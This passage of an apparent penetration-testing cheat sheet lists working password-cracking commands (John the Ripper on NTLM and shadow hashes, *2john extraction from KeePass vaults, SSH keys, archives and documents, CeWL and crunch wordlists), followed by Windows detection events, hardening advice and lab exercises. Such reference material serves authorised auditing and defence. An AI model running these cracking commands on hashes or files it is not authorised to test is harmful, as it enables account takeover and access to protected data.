john --wordlist=/usr/share/wordlists/rockyou.txt --rules --format=raw-sha512 hashes.txt
john --wordlist=/usr/share/wordlists/rockyou.txt --format=NT ntlm_hashes.txt
john --format=sha512crypt unshadowed.txt --wordlist=/usr/share/wordlists/rockyou.txt
john --incremental=ASCII unshadowed.txt
john --mask='?u?l?l?l?l?d?d?d' hashes.txt
john --show --format=raw-sha512 hashes.txt
john --pot=/path/to/engagement.pot --wordlist=... hashes.txt

# Archive and private-key cracking helpers (names vary by install/package)
keepass2john vault.kdbx > keepass.hash && john --wordlist=rockyou.txt keepass.hash
ssh2john id_rsa > ssh.hash && john --wordlist=rockyou.txt ssh.hash
zip2john archive.zip > zip.hash && john --wordlist=rockyou.txt zip.hash
rar2john archive.rar > rar.hash && john --wordlist=rockyou.txt rar.hash
7z2john archive.7z > 7z.hash && john --wordlist=rockyou.txt 7z.hash
pdf2john document.pdf > pdf.hash && john --wordlist=rockyou.txt pdf.hash
office2john document.docx > office.hash && john --wordlist=rockyou.txt office.hash
gpg2john private.key > gpg.hash && john --wordlist=rockyou.txt gpg.hash
```

John supports dynamic formats, incremental modes, masks, and CPU/OpenCL builds; Hashcat is usually faster for GPU-friendly formats, while John Jumbo is excellent for archive/private-key formats and offline auditing. Always confirm exact `*2john` script names on your installed version (some modern packages use `ssh2john.py` or separate `john` scripts).

---

## 11. Wordlist Generation & Cracking Strategy

```bash
# CeWL: build a domain/application-specific wordlist from public pages
cewl https://target.example/ -d 4 -m 6 -w site_words.txt --with-numbers
# Combine with company terms and mutate with rules
cat site_words.txt <(printf 'Company\nProject\nSeason\n') | sort -u > custom.txt

# Crunch: character set/length and pattern
crunch 6 8 0123456789 -o digits_6_8.txt
crunch 8 8 -t 'Summer@@' -o summers.txt 2>/dev/null || true
# Wait: crunch -t requires @ for letters and % for digits; check `crunch -h` before use.

# Maskprocessor (hashcat-utils) for generating masks/counters
mp64 '?u?l?l?l?l?d?d?d' | head
# Hashcat-utils combinator/expander: combine wordlists/mutations
combinator.bin list1.txt list2.txt > combined.txt
# PRINCE-style candidate generation with hashcat-utils expander.bin (example)
expander.bin < base.txt > expanded.txt

# Username permutations
username-anarchy -i names.txt -o users.txt 2>/dev/null || true
```

Other resources: SecLists (`Passwords/`, `Usernames/`, `Pattern-Matching/`), `weakpass`/CrackStation wordlists (use legally/ethically and consider disk/time), keyboard-walk generators (`kwprocessor`), target-specific dictionaries (`cupp` interactive), and rules from hashcat (`best64`, `dive`, `hob064`, `rockyou-30000`, `T0XlC`, `OneRuleToRuleThemAll`, `NSAKEY`). More words does not always beat **better-targeted** words. For Windows domains, collect naming conventions, language/locale, company branding, seasonal patterns, and password policy length requirements before building masks.

**Distributed/GPU considerations:** benchmark mode speeds (`hashcat -b -m <mode>`), choose the fastest available device, monitor thermals/power, and use `--session`/`--restore` so progress survives interruption. For engagement data handling, isolate potfiles/hashes by client, encrypt at rest, and delete after evidence retention requirements end.

---

## 12. Defensive Controls, Attack Telemetry & Lab Exercises

- **Credential exposure telemetry:** Windows `4656`/`4663` (SAM/SECURITY/registry hive reads), Sysmon `10` (LSASS access), `7045` (suspicious driver/service), `4662` (DCSync replication access), `4768`/`4769`/`4771` (Kerberos anomalies), `4625`/`4771` (password spray/brute force), `4688`/Sysmon `1` (`reg save`, `rundll32 comsvcs`, `procdump`, Mimikatz strings).
- **Hardening:** Credential Guard + HVCI + LSA protection; Protected Users for Tier-0; disable LM/NTLM where possible; use gMSA and Windows LAPS; enforce SMB/LDAP signing and channel binding; disable LLMNR/NBT-NS/mDNS; block outbound SMB/DNS to internet; remove IPv6 where unnecessary; monitor/tier admin accounts; rotate passwords after presumed compromise; enforce strong password policy/phishing-resistant MFA.
- **Cracking defense cannot be done at the target once hashes leave**; prevention focuses on strong passwords/passphrases, MFA, minimizing hash storage/exposure, enforcing AES Kerberos, monitoring credential access, and rapid containment/credential rotation after suspected dumping.
- **Lab exercises:** (1) dump a lab SAM and parse with `secretsdump`; (2) crack NTLM, NetNTLMv2, Kerberoast RC4/AES, and AS-REP samples of varying difficulty; (3) extract a DPAPI blob in user context and with a lab domain backup key; (4) capture NetNTLMv2 with Responder in a lab network and relay to an unsigned SMB lab host; (5) compare telemetry before/after enabling Credential Guard/PPL.

---

## 13. Detection, Hardening & References

- Enable **Credential Guard (`VTL1`)** and **LSASS `RunAsPPL = 1`**; keep **WDigest `UseLogonCredential = 0`**.
- Monitor **Sysmon Event ID `10`** targeting `lsass.exe` (`0x1010`, `0x1410`, `0x1F3FFF`), Windows **`4662`** (`DCSync` replication GUIDs), and **`4656`/`4663`** on `SAM`/`SECURITY`.
- Enforce strong unique passphrases (length + randomness; screen against breached lists), rotate `krbtgt` twice after suspected compromise, and audit SMB shares continuously with Snaffler-style rules.
- Store backups and DPAPI recovery keys securely; restrict who holds replication rights and Domain Admin/Backup Operator membership; monitor for unusual LSASS handle access and hive exports.

- Microsoft Learn — [Configuring Additional LSA Protection (`RunAsPPL`)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- Microsoft Learn — [Credential Guard Overview](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/)
- Hashcat Wiki — [Hashcat Example Hashes & Modes](https://hashcat.net/wiki/doku.php?id=example_hashes)
- MITRE ATT&CK — [T1003: OS Credential Dumping](https://attack.mitre.org/techniques/T1003/) & [T1110.002: Password Cracking](https://attack.mitre.org/techniques/T1110/002/)
- Hashcat — [Wiki: Example Hashes](https://hashcat.net/wiki/doku.php?id=example_hashes) and [Rule-based Attack](https://hashcat.net/wiki/doku.php?id=rule_based_attack)
- John the Ripper — [Openwall Jumbo](https://www.openwall.com/john/) and [GitHub](https://github.com/openwall/john)
- Impacket — [`secretsdump.py`](https://github.com/fortra/impacket/blob/master/examples/secretsdump.py)
- `pypykatz` — [skelsec/pypykatz](https://github.com/skelsec/pypykatz)
- Responder — [lgandx/Responder](https://github.com/lgandx/Responder), Inveigh — [Kevin-Robertson/Inveigh](https://github.com/Kevin-Robertson/Inveigh), mitm6 — [dirkjanm/mitm6](https://github.com/dirkjanm/mitm6)
- SecLists — [Password & Username Wordlists](https://github.com/danielmiessler/SecLists)
- Microsoft Learn — [Protected Users Security Group](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
